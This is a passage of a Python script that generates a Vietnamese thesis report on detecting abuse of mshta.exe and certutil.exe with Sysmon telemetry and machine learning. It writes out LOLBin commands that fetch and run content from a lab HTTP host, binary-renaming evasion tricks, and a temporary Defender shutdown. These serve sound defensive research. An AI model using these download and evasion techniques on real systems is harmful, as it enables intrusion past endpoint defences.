    add_sec(doc, "1.4. Bố cục báo cáo")
    add_body(
        doc,
        "Phần còn lại của báo cáo gồm 5 chương và 1 phụ lục: Chương 2 trình bày cơ sở lý thuyết về LOLBins, PE metadata, Sysmon và học máy giải thích được; Chương 3 mô tả kiến trúc lab cô lập, quy trình an toàn, bộ dữ liệu 664 mẫu sau làm sạch và phân tích log Sysmon thực tế; Chương 4 đi sâu vào thiết kế 3 lớp phát hiện và Ensemble; Chương 5 phân tích quá trình sửa lỗi v1→v2, kết quả đánh giá (bao gồm 20-seed và LOSO), Ablation và SHAP; Chương 6 thảo luận giới hạn, bề mặt né tránh và hướng phát triển; Phụ lục A cung cấp quy tắc Sigma YAML hợp lệ tương đương Lớp 1."
    )

    # =========================================================================
    # CHƯƠNG 2: CƠ SỞ LÝ THUYẾT VÀ CƠ CHẾ KỸ THUẬT
    # =========================================================================
    add_chapter(doc, "2", "Cơ sở lý thuyết và cơ chế kỹ thuật")

    add_sec(doc, "2.1. Khái niệm LOLBins và Chuỗi tấn công (Attack Chain)")
    add_body(
        doc,
        "LOLBins (Living-off-the-Land Binaries) là tập hợp các tệp thực thi nhị phân hợp pháp đi kèm hệ điều hành nhưng sở hữu những chức năng phụ ngoài ý muốn như tải tệp qua mạng, giải mã dữ liệu hoặc thực thi mã script [2]. Trong thực tế, một chuỗi tấn công (Attack Chain) sử dụng LOLBins thường diễn ra qua 5 giai đoạn liên tiếp:"
    )
    add_bullet(doc, "Nạn nhân mở tệp đính kèm lừa đảo (tài liệu Office có macro, tệp shortcut .lnk) hoặc bị lừa dán lệnh vào hộp thoại Run (ClickFix), khởi phát tiến trình ban đầu như winword.exe hoặc cmd.exe.", bold_prefix="Giai đoạn 1 — Initial Access: ")
    add_bullet(doc, "Tiến trình mở đầu gọi LOLBin (mshta.exe / certutil.exe), thường kèm kỹ thuật che giấu như đổi tên tệp hoặc lồng nhiều tầng shell (MITRE T1218) — phát sinh Sysmon EID 1.", bold_prefix="Giai đoạn 2 — Proxy Execution & Evasion: ")
    add_bullet(doc, "LOLBin kết nối ra máy chủ C2 qua HTTP/HTTPS để tải script hoặc payload (MITRE T1105) — phát sinh Sysmon EID 3 (khi không lấy từ bộ nhớ đệm cục bộ).", bold_prefix="Giai đoạn 3 — Ingress Tool Transfer: ")
    add_bullet(doc, "Giải mã payload Base64 (MITRE T1140) và ghi xuống thư mục mà tài khoản người dùng thường có quyền ghi (user-writable như C:\\Users\\Public, %TEMP%) — phát sinh Sysmon EID 11.", bold_prefix="Giai đoạn 4 — Deobfuscation & Staging: ")
    add_bullet(doc, "Chạy payload chính để thiết lập bền vững (persistence), đọc bộ nhớ LSASS đánh cắp thông tin đăng nhập hoặc trích xuất dữ liệu ra ngoài (exfiltration). Trong đồ án này, hệ thống chủ động dừng trước giai đoạn 5 để tuân thủ an toàn phòng lab.", bold_prefix="Giai đoạn 5 — Post-Exploitation: ")

    add_sec(doc, "2.2. Cơ chế hoạt động của mshta.exe (MITRE T1218.005 & T1059.005)")
    add_body(
        doc,
        "Theo tài liệu kỹ thuật Microsoft và MITRE ATT&CK [3, 15], mshta.exe (Microsoft HTML Application Host) là công cụ hệ thống cho phép chạy các tệp ứng dụng HTML (.hta). Về mặt lý thuyết kiến trúc Windows, khi thực thi, mshta.exe nạp thư viện mshtml.dll (nhân Trident) để phân tích nội dung HTML và gọi COM Active Scripting engine (vbscript.dll hoặc jscript.dll qua giao diện IActiveScript) để chạy trực tiếp mã VBScript (MITRE T1059.005 — Command and Scripting Interpreter: Visual Basic) hoặc JScript bên trong với đầy đủ đặc quyền của tiến trình hiện tại, không bị ràng buộc bởi sandbox trình duyệt."
    )
    add_body(
        doc,
        "Khi truyền đối số là một URL (ví dụ mshta.exe http://192.168.153.1:8000/admin_tool.hta), lớp mạng WinINet/urlmon.dll tải nội dung HTA về bộ nhớ để thực thi ngay mà kẻ tấn công không cần bước tải tệp nhị phân xuống đĩa trước. (Lưu ý: các DLL/API nêu trên được dẫn theo tài liệu cơ chế Windows; tệp cấu hình sysmonconfig.xml trong lab khai báo lọc ProcessCreate, NetworkConnect, DnsQuery, FileCreate và chưa bật EID 7 ImageLoad hay Process Monitor để chụp trực tiếp chuỗi nạp DLL.)"
    )
    add_code_block(
        doc,
        "Trích đoạn 2.1: Mã nguồn tệp mẫu vô hại admin_tool.hta (11 dòng, lab/admin_tool.hta)",
        '<html><head>\n'
        '<HTA:APPLICATION ID="d05" SHOWINTASKBAR="no" WINDOWSTATE="minimize"/>\n'
        '<script language="VBScript">\n'
        'Sub Window_OnLoad\n'
        '  Set fso = CreateObject("Scripting.FileSystemObject")\n'
        '  Set f = fso.CreateTextFile("C:\\D05_Lab\\markers\\mshta_marker.txt", True)\n'
        '  f.WriteLine "D05_MARKER " & Now\n'
        '  f.Close\n'
        '  window.close\n'
        'End Sub\n'
        '</script></head><body></body></html>'
    )
    add_body(
        doc,
        "Trích đoạn 2.1 minh họa rõ cơ chế hoạt động thực tế của mshta.exe: thẻ <HTA:APPLICATION> đặt thuộc tính SHOWINTASKBAR=\"no\" và WINDOWSTATE=\"minimize\" để ẩn cửa sổ thực thi; ngay khi sự kiện Window_OnLoad kích hoạt, trình thông dịch VBScript (T1059.005) khởi tạo đối tượng COM Scripting.FileSystemObject nhằm ghi đúng một dòng văn bản vô hại vào tệp marker (tạo ra Sysmon EID 11) rồi tự đóng tiến trình bằng window.close."
    )

    add_sec(doc, "2.3. Cơ chế hoạt động của certutil.exe (MITRE T1105 & T1140)")
    add_body(
        doc,
        "certutil.exe là tiện ích dòng lệnh quản lý dịch vụ chứng chỉ số trên Windows, thường dùng hợp pháp với các cờ như -hashfile (tính mã băm SHA256/MD5), -store My (liệt kê kho chứng chỉ cá nhân) hoặc -encode (mã hóa Base64). Hai nhóm tính năng thường xuyên bị lạm dụng gồm [4, 5]:"
    )
    add_bullet(doc, "Cờ -urlcache -split -f <URL> <file_đích> gọi xuống thư viện Windows CryptoAPI (cryptnet.dll / CryptRetrieveObjectByUrl theo tài liệu Windows). Cờ -f (force) yêu cầu bỏ qua cache cũ và ép ghi đè, cờ -split tách đối tượng tải về thành tệp riêng. Trong thực nghiệm, một lệnh certutil -urlcache -split -f thường phát sinh 2 kết nối TCP/HTTP GET và đồng thời tạo cả tệp đích lẫn bản đệm trong thư mục INetCache.", bold_prefix="Tải tài nguyên từ xa (T1105): ")
    add_bullet(doc, "Cờ -decode <file_b64> <file_đích> giải mã chuỗi Base64 thành tệp nhị phân hoặc script gốc, giúp kẻ tấn công ngụy trang payload dưới dạng văn bản thuần khi truyền qua mạng.", bold_prefix="Giải mã dữ liệu (T1140): ")

    add_sec(doc, "2.4. Cấu trúc PE Metadata (OriginalFileName) và kỹ thuật đổi tên (MITRE T1036.003)")
    add_body(
        doc,
        "Mọi tệp thực thi trên Windows đều tuân theo định dạng PE (Portable Executable) [6]. Trong section .rsrc (Resource Section) của tệp PE có cấu trúc VS_VERSION_INFO (bảng StringFileInfo) lưu thông tin biên dịch gốc của nhà sản xuất như CompanyName, FileDescription và OriginalFileName (ví dụ CertUtil.exe, MSHTA.EXE). Khi kẻ tấn công thực hiện kỹ thuật Masquerading: Rename Legitimate Utilities (MITRE ATT&CK T1036.003 [14]) — sao chép và đổi tên tệp trên hệ thống tệp NTFS (vd certutil.exe → C:\\Users\\Public\\cu.exe ở V02, hoặc cmd.exe → C:\\Users\\Public\\winword.exe ở V03) — chỉ tên đường dẫn (Image) thay đổi, còn dữ liệu trong .rsrc giữ nguyên và được Sysmon tự động trích xuất vào trường OriginalFileName của EID 1. (Lưu ý: đồ án xác minh thuộc tính này thông qua trường OriginalFileName do Sysmon trích xuất từ PE header khi tạo tiến trình, chưa chạy thêm công cụ phân tích cấu trúc PE độc lập như PE-bear hay Sigcheck trong buổi thu thập.)"
    )
    add_note_box(doc, "Chú thích kỹ thuật về toàn vẹn chữ ký số:", "Kẻ tấn công có thể dùng công cụ chỉnh sửa tài nguyên PE để patch lại trường OriginalFileName trong .rsrc. Tuy nhiên, hành động này sẽ làm thay đổi mã băm tệp và lập tức vô hiệu hóa chữ ký số Authenticode của Microsoft. Vì vậy, ngoài thực tế cần kết hợp OriginalFileName với kiểm tra trạng thái chữ ký số.")

    add_sec(doc, "2.5. Sysmon Telemetry và vai trò của ProcessGuid")
    add_body(
        doc,
        "Sysmon (System Monitor) thuộc bộ công cụ Microsoft Sysinternals hoạt động ở mức dịch vụ hệ thống và driver nhân, ghi nhận chi tiết hoạt động máy tính vào kênh Microsoft-Windows-Sysmon/Operational [7]. Đồ án sử dụng 3 mã sự kiện cốt lõi khớp đúng vòng đời tấn công LOLBins: EID 1 (Process Create), EID 3 (Network Connection) và EID 11 (File Create); đồng thời thu thêm EID 22 (DNS Query) để phục vụ mở rộng (trong lab Host-only gọi thẳng IP nội bộ nên EID 22 không phát sinh cho PoC)."
    )
    add_body(
        doc,
        "Sysmon cấp cho mỗi tiến trình một mã ProcessGuid duy nhất toàn cục. Việc ghép nối EID 1, EID 3, EID 11 và dựng cây tiến trình cha-ông-con bằng ProcessGuid/ParentProcessGuid loại bỏ hoàn toàn lỗi trùng lặp của ProcessId (PID), vốn có thể bị Windows tái sử dụng sau khi tiến trình cũ kết thúc."
    )

    add_sec(doc, "2.6. Phòng thủ theo chiều sâu, Random Forest và SHAP")
    add_body(
        doc,
        "Nguyên lý Defense-in-Depth đề xuất kết hợp nhiều lớp phát hiện độc lập nhằm giảm thiểu điểm mù đơn lẻ. Ở lớp học máy, thuật toán Random Forest (Breiman, 2001) [8] xây dựng tập hợp 200 cây quyết định độc lập theo cơ chế Bagging rồi bỏ phiếu, ổn định trên dữ liệu bảng cỡ vừa có đặc trưng hỗn hợp mà không đòi hỏi chuẩn hóa dữ liệu hay tinh chỉnh phức tạp. Để mở 'hộp đen' của rừng cây, đồ án áp dụng SHAP TreeExplainer (Lundberg & Lee, 2017) [9] nhằm định lượng mức đóng góp biên của từng đặc trưng lên xác suất dự đoán."
    )

    # =========================================================================
    # CHƯƠNG 3: THIẾT KẾ PHÒNG LAB, AN TOÀN THỰC NGHIỆM VÀ TẬP DỮ LIỆU
    # =========================================================================
    add_chapter(doc, "3", "Thiết kế phòng lab, an toàn thực nghiệm và tập dữ liệu")

    add_sec(doc, "3.1. Kiến trúc phòng lab cô lập")
    add_body(
        doc,
        "Toàn bộ quá trình mô phỏng hành vi tấn công và thu thập log được triển khai trong môi trường máy ảo cô lập trên VMware Workstation. Máy ảo Windows 10 x64 kết nối với máy Host qua mạng Host-only (VMnet1, dải 192.168.153.0/24) và không cấu hình Default Gateway nhằm chặn tuyệt đối mọi lưu lượng ra Internet. Hình 3.1 minh họa kiến trúc tổng thể và Bảng 3.1 tóm tắt cấu hình chi tiết."
    )
    add_figure(doc, IMG_ARCH, "Hình 3.1: Kiến trúc tổng thể hệ thống lab cô lập và pipeline phát hiện D05.", width_cm=13.5)

    add_styled_table(
        doc,
        "Bảng 3.1: Thông số cấu hình môi trường thực nghiệm",
        ["Thành phần", "Cấu hình chi tiết"],
        [
            ["Hypervisor & VM", "VMware Workstation; Windows 10 x64 (tên LOLBins), 2 vCPU, 4 GB RAM, 60 GB đĩa"],
            ["Mạng cô lập", "Host-only (VMnet1), dải 192.168.153.0/24; Host = 192.168.153.1; không Default Gateway"],
            ["Múi giờ & Tài khoản", "UTC (khớp tuyệt đối trường UtcTime trong Sysmon); tài khoản cục bộ admin"],
            ["Sysmon", "Sysmon64.exe (sysmonconfig.xml, schema 4.90): ghi toàn bộ ProcessCreate (1), NetworkConnect (3), DNSQuery (22); lọc FileCreate (11) theo \\Users\\, \\Temp\\, D05_Lab"],
            ["HTTP Server giả lập", "Chạy trên máy Host: python -m http.server 8000 --bind 192.168.153.1 (thư mục C:\\D05_srv)"],
            ["Snapshot Rollback", "S0_CLEAN_BASE (sạch) → S1_LOGGING_READY (có Sysmon) → S2_SCRIPTS_READY (sẵn script)"],
        ],
        col_widths_cm=[4.5, 11.5],
    )

    add_sec(doc, "3.2. Danh mục kiểm tra an toàn thực nghiệm (Safety Checklist)")
    add_body(
        doc,
        "Mọi thử nghiệm đều tuân thủ 9 nguyên tắc kiểm soát an toàn trong Bảng 3.2 (tổng hợp từ SAFETY_CHECKLIST.md)."
    )
    add_styled_table(
        doc,
        "Bảng 3.2: Danh mục kiểm tra an toàn thực nghiệm (Safety Checklist)",
        ["STT", "Hạng mục an toàn", "Biện pháp đảm bảo & Bằng chứng kiểm chứng", "Trạng thái"],
        [
            ["1", "VM cô lập & Rollback", "3 snapshot S0/S1/S2 trong VMware; revert về S2 giữa mỗi đợt thu log", "Đạt"],
            ["2", "Không kết nối Internet", "Mạng Host-only không Default Gateway; Test-NetConnection 8.8.8.8 trả False", "Đạt"],
            ["3", "Không payload phá hoại", "Tệp .hta chỉ chạy VBScript ghi 1 dòng text vào mshta_marker.txt", "Đạt"],
            ["4", "Không C2 Internet", "HTTP server bind duy nhất IP 192.168.153.1:8000 phục vụ 2 tệp tĩnh vô hại", "Đạt"],
            ["5", "Không đánh cắp dữ liệu", "Không đọc LSASS, trình duyệt; không exfiltration dữ liệu thật", "Đạt"],
            ["6", "Không persistence", "Không tạo Run key, Scheduled Task hay Service; revert xóa sạch thay đổi", "Đạt"],
            ["7", "Không phát tán mẫu", "Chỉ xuất tệp log (.jsonl, .csv) ra Host; không copy mẫu thực thi ra ngoài", "Đạt"],
            ["8", "Ghi nhận thay đổi AV", "Ghi rõ lý do tắt tạm Defender ở batch4 (bằng chứng Trojan:Win32/Ceprolad.A)", "Đạt"],
            ["9", "Dọn dẹp sau thực nghiệm", "Revert VM về S0_CLEAN_BASE sau khi hoàn tất đồ án", "Đạt"],
        ],
        col_widths_cm=[1.2, 4.0, 9.0, 1.8],
    )

    add_sec(doc, "3.3. Thiết kế 13 kịch bản tự động và phiên nền thủ công")
    add_body(
        doc,
        "Dựa trên khung MITRE ATT&CK và danh mục LOLBAS, script tự động runner.ps1 chạy 13 kịch bản (xáo trộn thứ tự trong mỗi vòng lặp 20 lượt, cách nhau 3–4,5 giây để tránh chồng chéo cửa sổ thời gian và tự động ghi mốc start_utc, end_utc vào ground_truth.csv), kết hợp một phiên thao tác tay kéo dài 21 phút (BG). Tổng cộng thu được 664 mẫu sau làm sạch (304 mẫu benign và 360 mẫu malicious_sim). Do mỗi kịch bản tự động lặp lại cùng một lệnh, toàn bộ 664 mẫu chỉ chứa đúng 17 chuỗi CommandLine duy nhất (Bảng 3.3)."
    )
    add_styled_table(
        doc,
        "Bảng 3.3: Danh sách 14 kịch bản (13 tự động + nền BG) và số lượng mẫu sau làm sạch",
        ["Mã", "Nhóm", "Mô tả hành vi thực thi", "Số mẫu"],
        [
            ["B01", "Benign", "certutil -hashfile tính SHA256 tệp report.txt", "60"],
            ["B02", "Benign", "certutil -store My xem kho chứng chỉ cá nhân", "60"],
            ["B03", "Benign", "certutil -encode mã hóa Base64 ghi vào D05_Lab\\out", "60"],
            ["B04", "Benign", "mshta mở tệp helpdesk.hta hợp lệ trong C:\\Program Files\\", "60"],
            ["B05", "Benign", "Tương tự B04 nhưng gọi gián tiếp qua cmd.exe", "60"],
            ["BG", "Benign (nền)", "Thao tác tay 21 phút (Notepad, Calculator, ipconfig, 4 lệnh LOLBin chuẩn)", "4"],
            ["P01", "PoC gốc", "mshta mở tệp admin_tool.hta cục bộ ngoài Program Files", "60"],
            ["P02", "PoC gốc", "mshta tải và chạy admin_tool.hta trực tiếp từ URL server lab", "60"],
            ["P03", "PoC gốc", "certutil -urlcache -split -f tải marker.txt về C:\\Users\\Public\\m.txt", "20*"],
            ["P04", "PoC gốc", "certutil -decode giải mã marker.b64 ghi ra C:\\Users\\Public\\m2.txt", "60"],
            ["V01", "Biến thể", "mshta đổi kiểu chữ hoa/thường & khoảng trắng (MsHtA.eXe)", "60"],
            ["V02", "Biến thể", "Copy certutil.exe đổi tên thành C:\\Users\\Public\\cu.exe + -urlcache", "20*"],
            ["V03", "Biến thể", "Copy cmd.exe đổi tên thành winword.exe rồi gọi certutil -urlcache", "20*"],
            ["V04", "Biến thể", "Chuỗi 2 tầng cmd.exe → powershell.exe (ẩn) → mshta.exe kèm URL", "60"],
            ["Tổng", "", "304 mẫu Benign + 360 mẫu Malicious_sim (17 CommandLine duy nhất)", "664"],
        ],
        col_widths_cm=[1.5, 2.6, 9.9, 2.0],
        bold_last=True,
    )

    add_sec(doc, "3.4. Thiết kế 4 biến thể né tránh (V01–V04), Trade-off và Bằng chứng Telemetry thực tế")
    add_body(
        doc,
        "Bốn biến thể né tránh (V01–V04) được phát triển từ PoC gốc để quan sát trade-off giữa thay đổi cú pháp/cấu trúc tiến trình và dấu vết trong Sysmon (Bảng 3.4). Qua đối chiếu trực tiếp với tệp chain_predictions.csv, có một hiện tượng telemetry đáng chú ý ở sự kiện mạng EID 3: trong khi P03 (20/20) và V02 (20/20) đều ghi nhận 2 kết nối TCP trong cửa sổ 30 giây, thì P02 chỉ ghi nhận EID 3 ở 17/60 mẫu, còn V04 (0/60) và V03 (0/20) không ghi nhận EID 3 gắn với ProcessGuid của tiến trình LOLBin. Dù log EID 11 của P03/V02 cho thấy sự hiện diện của bộ đệm INetCache, riêng trường hợp V03 (vốn chạy cùng cờ -urlcache -f như P03) vẫn thiếu EID 3 cho thấy giả thuyết cache đơn thuần chưa giải thích trọn vẹn nguyên nhân — hiện tượng này cần được đối chiếu thêm với access log của HTTP server và kiểm tra cơ chế ghi nhận kết nối ngắn của Sysmon ở giai đoạn mở rộng."
    )
    add_styled_table(
        doc,
        "Bảng 3.4: Phân tích Trade-off của 4 biến thể né tránh (V01–V04) dựa trên telemetry thực tế",
        ["Biến thể", "Thay đổi so với PoC gốc", "Dấu vết quan sát thực tế trong Sysmon", "Lớp phát hiện (chỉ tính held-out cho ML)"],
        [
            ["V01", "Đổi kiểu chữ & khoảng trắng (MsHtA.eXe)", "CommandLine chữ hoa-thường lẫn lộn; đường dẫn ngoài Program Files; EID 11 ghi marker", "Lớp 1 (path + case), Lớp 3 (EID 11); nằm trong tập train Lớp 2"],
            ["V02", "Đổi tên binary (certutil.exe → cu.exe)", "Image = C:\\Users\\Public\\cu.exe nhưng OriginalFileName = CertUtil.exe; EID 3 (20/20) & EID 11", "Lớp 1, Lớp 2 (held-out), Lớp 3 (EID 3 + EID 11)"],
            ["V03", "Đổi tên parent (cmd.exe → winword.exe)", "ParentImage = winword.exe (ngoài whitelist); EID 11 (20/20), 0/20 có EID 3 trong 30s", "Lớp 1 (parent lạ + urlcache), Lớp 3 (EID 11); nằm trong tập train Lớp 2"],
            ["V04", "Chuỗi 2 tầng cmd → powershell → mshta + URL", "EID 1 (2 cấp tổ tiên cmd→ps→mshta) + EID 11 (59/60); 0/60 có EID 3 trong 30s", "Lớp 1 (ps+URL), Lớp 3 (grandparent+URL + EID 11); nằm trong tập train Lớp 2"],
        ],
        col_widths_cm=[1.7, 3.8, 5.7, 4.8],
    )
    add_figure(doc, IMG_P01, "Hình 3.2: Mô hình luồng thực thi kịch bản đơn tầng P01 (EID 1 và EID 11).", width_cm=12.5)
    add_figure(doc, IMG_V04, "Hình 3.3: Mô hình luồng chuỗi 2 tầng V04 (phân biệt thực nghiệm EID 1/11 và EID 3 không ghi nhận trong cửa sổ 30s).", width_cm=14.0)

    add_subsec(doc, "Bằng chứng ảnh chụp và trích đoạn Telemetry Sysmon thực tế")
    add_body(
        doc,
        "Hình 3.4 và Hình 3.5 ghi lại trực tiếp màn hình thực nghiệm trong phiên chạy kiểm chứng trực tiếp ngày 09/12/2026 trên máy ảo Windows 10 và HTTP Server phía Host (tách biệt với tập log định lượng thu ngày 15/11/2026 trong D05_data/): quá trình sao chép đổi tên certutil.exe → cu.exe (T1036.003), tải tệp marker qua HTTP (T1105), Event Viewer hiển thị chuỗi sự kiện Sysmon trên kênh Operational (bao gồm cả EID 5 ProcessTerminate do Sysmon ghi nhận mặc định, trong khi tập .jsonl xuất qua lệnh Get-WinEvent lọc riêng 4 mã 1, 3, 11, 22), và log HTTP Server ghi nhận truy vấn GET /admin_tool.hta cùng 2 lần GET /marker.txt từ IP máy ảo 192.168.153.162."
    )
    add_figure(doc, IMG_LAB_VM, "Hình 3.4: Ảnh chụp phiên kiểm chứng ngày 09/12/2026 trên máy ảo Windows 10 (PowerShell thực thi V02/cu.exe và danh sách sự kiện Sysmon EID 1, 3, 5, 11 trong Event Viewer).", width_cm=14.5)
    add_figure(doc, IMG_LAB_HTTP, "Hình 3.5: Ảnh chụp phiên kiểm chứng ngày 09/12/2026 trên HTTP Server máy host (192.168.153.1:8000) ghi nhận GET /admin_tool.hta và 2 lần GET /marker.txt.", width_cm=14.0)

    add_body(
        doc,
        "Vì khung Event Viewer ở Hình 3.4 hiển thị danh sách tổng quan, Trích đoạn 3.0 cung cấp chi tiết đầy đủ của chính sự kiện EID 1 (cu.exe lúc 15:39:33 ngày 09/12/2026) để đối chiếu trường PE OriginalFileName: CertUtil.exe; tiếp theo là các trích đoạn 3.1–3.3 rút trực tiếp từ tệp sysmon_batch*.jsonl (ngày 15/11/2026) của P02, P03, V02 và V04:"
    )
    add_code_block(
        doc,
        "Trích đoạn 3.0: Chi tiết sự kiện Sysmon EID 1 của cu.exe trong phiên chụp Hình 3.4 (09/12/2026)",
        'Process Create (EID 1) | UtcTime: 2026-12-09 15:39:33.424 | ProcessId: 3452\n'
        '  Image           : C:\\Users\\Public\\cu.exe\n'
        '  OriginalFileName: CertUtil.exe   | Description: CertUtil.exe | Company: Microsoft Corporation\n'
        '  CommandLine     : "C:\\Users\\Public\\cu.exe" -urlcache -split -f http://192.168.153.1:8000/marker.txt C:\\Users\\Public\\m.txt\n'
        '  ParentImage     : C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe (PID: 4860)\n'
        '  Hashes          : SHA256=BF072F9A6A15B550B13AE86A4FBD3FA809D2A13236847AE9FA9A68F41386106E'
    )
    add_code_block(
        doc,
        "Trích đoạn 3.1: Log Sysmon thực tế của P02 (mẫu có đủ EID 1, EID 3, EID 11)",
        '[EID 1 - ProcessCreate] UtcTime: 2026-11-15 11:57:58.208\n'
        '  ProcessGuid     : {15b19e37-9e46-6af9-1b03-000000000500}\n'
        '  Image           : C:\\Windows\\System32\\mshta.exe  |  OriginalFileName: MSHTA.EXE\n'
        '  CommandLine     : "C:\\Windows\\system32\\mshta.exe" http://192.168.153.1:8000/admin_tool.hta\n'
        '  ParentImage     : C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n'
        '[EID 3 - NetworkConnect] DestinationIp: 192.168.153.1 | DestinationPort: 8000 | Protocol: tcp\n'
        '[EID 11 - FileCreate]    UtcTime: 2026-11-15 11:57:58.459 (+251ms)\n'
        '  TargetFilename  : C:\\D05_Lab\\markers\\mshta_marker.txt'
    )
    add_code_block(
        doc,
        "Trích đoạn 3.2: Log Sysmon thực tế của P03 & V02 (certutil -urlcache & bản đổi tên cu.exe)",
        '--- P03 (certutil gốc) ---\n'
        '[EID 1] UtcTime: 2026-11-15 13:38:44.584 | GUID: {15b19e37-b5e4-6af9-4806-000000000500}\n'
        '  Image: C:\\Windows\\System32\\certutil.exe | OriginalFileName: CertUtil.exe\n'
        '  Cmd  : "C:\\Windows\\system32\\certutil.exe" -urlcache -split -f http://192.168.153.1:8000/marker.txt C:\\Users\\Public\\m.txt\n'
        '[EID 3] 2 kết nối TCP tới 192.168.153.1:8000\n'
        '[EID 11] TargetFilename: C:\\Users\\Public\\m.txt\n'
        '[EID 11] TargetFilename: C:\\Users\\admin\\AppData\\Local\\Microsoft\\Windows\\INetCache\\IE\\RRTRH7X4\\marker[1].txt\n\n'
        '--- V02 (đổi tên thành cu.exe nhưng PE OriginalFileName giữ nguyên) ---\n'
        '[EID 1] UtcTime: 2026-11-15 13:38:50.973 | GUID: {15b19e37-b5ea-6af9-4d06-000000000500}\n'
        '  Image: C:\\Users\\Public\\cu.exe | OriginalFileName: CertUtil.exe  (is_renamed = True)\n'
        '  Cmd  : "C:\\Users\\Public\\cu.exe" -urlcache -split -f http://192.168.153.1:8000/marker.txt C:\\Users\\Public\\m.txt\n'
        '[EID 3] 2 kết nối TCP tới 192.168.153.1:8000\n'
        '[EID 11] TargetFilename: C:\\Users\\Public\\m.txt (+ bản đệm INetCache\\IE\\RRTRH7X4\\marker[1].txt)'
    )
    add_code_block(
        doc,
        "Trích đoạn 3.3: Log Sysmon thực tế của V04 (chuỗi 2 tầng cmd -> powershell -> mshta, không có EID 3)",
        '[EID 1] UtcTime: 2026-11-15 12:00:45.590 | GUID: {15b19e37-9eed-6af9-8c03-000000000500}\n'
        '  Image           : C:\\Windows\\System32\\mshta.exe  |  OriginalFileName: MSHTA.EXE\n'
        '  CommandLine     : "C:\\Windows\\system32\\mshta.exe" http://192.168.153.1:8000/admin_tool.hta\n'
        '  ParentImage     : C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n'
        '  GrandparentImage: C:\\Windows\\System32\\cmd.exe (truy vết qua ParentProcessGuid)\n'
        '[EID 11] UtcTime: 2026-11-15 12:00:45.830 (+240ms) | TargetFilename: C:\\D05_Lab\\markers\\mshta_marker.txt\n'
        '  (Không ghi nhận EID 3 trong cửa sổ 30s cho tiến trình này)'
    )

    add_sec(doc, "3.5. Quy trình thu thập và sự cố Windows Defender")
    add_body(
        doc,
        "Dữ liệu được thu qua 3 đợt chính (batch1–batch3; mỗi đợt 20 vòng, revert về S2 giữa các đợt) và 1 phiên nền. Trong cấu hình sysmonconfig.xml (schema 4.90), các mục ProcessCreate (1), NetworkConnect (3) và DnsQuery (22) để onmatch=\"exclude\" rỗng (ghi toàn bộ), còn FileCreate (11) lọc theo \\Users\\, \\Temp\\, D05_Lab; lệnh PowerShell xuất log Get-WinEvent lọc đích danh 4 mã Id=1,3,11,22 (không xuất EID 5). Sau khi gộp 16.062 dòng JSONL thô và khử 8.740 bản ghi trùng (do batch3 lẫn log batch2), tập dữ liệu giữ lại đúng 7.322 sự kiện duy nhất gồm: 2.427 EID 1, 492 EID 3, 1.605 EID 11 và 2.798 EID 22 (tổng = 7.322). Bảng 3.5 thống kê 6 tên miền (QueryName) phổ biến nhất trong 2.798 sự kiện EID 22, xác nhận 0/2.798 truy vấn đến từ mshta.exe hoặc certutil.exe vì máy chủ lab gọi trực tiếp IP nội bộ 192.168.153.1:8000."
    )
    add_styled_table(
        doc,
        "Bảng 3.5: Thống kê 6 tên miền (QueryName) phổ biến nhất trong 2.798 sự kiện Sysmon EID 22",
        ["Tên miền truy vấn (QueryName)", "Tiến trình phát sinh chủ yếu", "Số lượt", "Tỷ lệ"],
        [
            ["outlookmobile-office365-tas.msedge.net", "HxTsr.exe (Windows Communications Apps)", "2.327", "83,2%"],
            ["slscr.update.microsoft.com", "svchost.exe (Windows Update)", "154", "5,5%"],
            ["displaycatalog.mp.microsoft.com", "svchost.exe / WinStore.App.exe", "77", "2,8%"],
            ["settings-win.data.microsoft.com", "svchost.exe (Windows Telemetry)", "43", "1,5%"],
            ["config.edge.skype.com", "msedge.exe / MicrosoftEdgeUpdate.exe", "33", "1,2%"],
            ["www.bing.com", "msedge.exe / Search", "30", "1,1%"],
            ["Các tên miền nền Windows khác (0 từ LOLBins)", "svchost.exe, OneDrive, Sysmon64.exe...", "134", "4,8%"],
        ],
        col_widths_cm=[6.5, 5.7, 1.9, 1.9],
        font_sz=10.5,
    )
    add_note_box(
        doc,
        "Ghi nhận thực tế về Windows Defender:",
        "Ở batch1–3, toàn bộ 3 kịch bản dùng certutil -urlcache (P03, V02, V03) đều vắng mặt trong log Sysmon. Truy vấn lịch sử Windows Defender ghi nhận bằng chứng trực tiếp của V03 (Trojan:Win32/Ceprolad.A trên dòng lệnh winword.exe /c certutil.exe -urlcache -split -f ...; Action: Remove). Từ bằng chứng trực tiếp này cùng việc P03 và V02 sử dụng cùng tham số -urlcache và cùng mất tiến trình trước khi Sysmon kịp ghi EID 1, tác giả suy luận cả 3 kịch bản đều bị Defender chặn, nên đã tạm tắt Real-time Protection và Behavior Monitoring trong VM cô lập để chạy bổ sung batch4 (20 mẫu/kịch bản)."
    )

    # =========================================================================
    # CHƯƠNG 4: THIẾT KẾ HỆ THỐNG PHÁT HIỆN ĐA LỚP
    # =========================================================================
    add_chapter(doc, "4", "Thiết kế hệ thống phát hiện đa lớp")

    add_sec(doc, "4.1. Tiền xử lý, gán nhãn và trích xuất 18 đặc trưng tĩnh (parse_label.py)")
    add_body(
        doc,
        "Pipeline đầu vào lọc các sự kiện EID 1 theo điều kiện OriginalFileName.lower() ∈ {'certutil.exe', 'mshta.exe'} nhằm không bỏ sót binary bị đổi tên. Mỗi sự kiện được đối chiếu mốc thời gian Time với khoảng [start_utc, end_utc] của ground_truth.csv và background_window.csv (loại 5 sự kiện ngoài cửa sổ), thu được 664 mẫu sau làm sạch. Từ đây, 18 đặc trưng kỹ thuật được trích xuất (Bảng 4.1) và xuất ra dataset.csv; toàn bộ cột định danh (Time, ProcessGuid, batch, run_id, scenario_id, label, user) đều được loại khỏi ma trận đặc trưng ML."
    )
    add_styled_table(
        doc,
        "Bảng 4.1: Danh mục 18 đặc trưng tĩnh đầu vào cho mô hình Lớp 2",
        ["Nhóm đặc trưng", "Tên cột đặc trưng", "Kiểu dữ liệu", "Ý nghĩa phát hiện"],
        [
            ["Danh tính & Đổi tên (2)", "original_filename, is_renamed", "Phân loại / Bool", "Nhận diện binary gốc và hành vi đổi tên (V02)"],
            ["Vị trí & Thư mục (4)", "path_is_system32, path_is_programfiles, path_is_userwritable, current_dir_is_lab_or_user", "Boolean", "Phát hiện LOLBin bị chép ra vùng user-writable"],
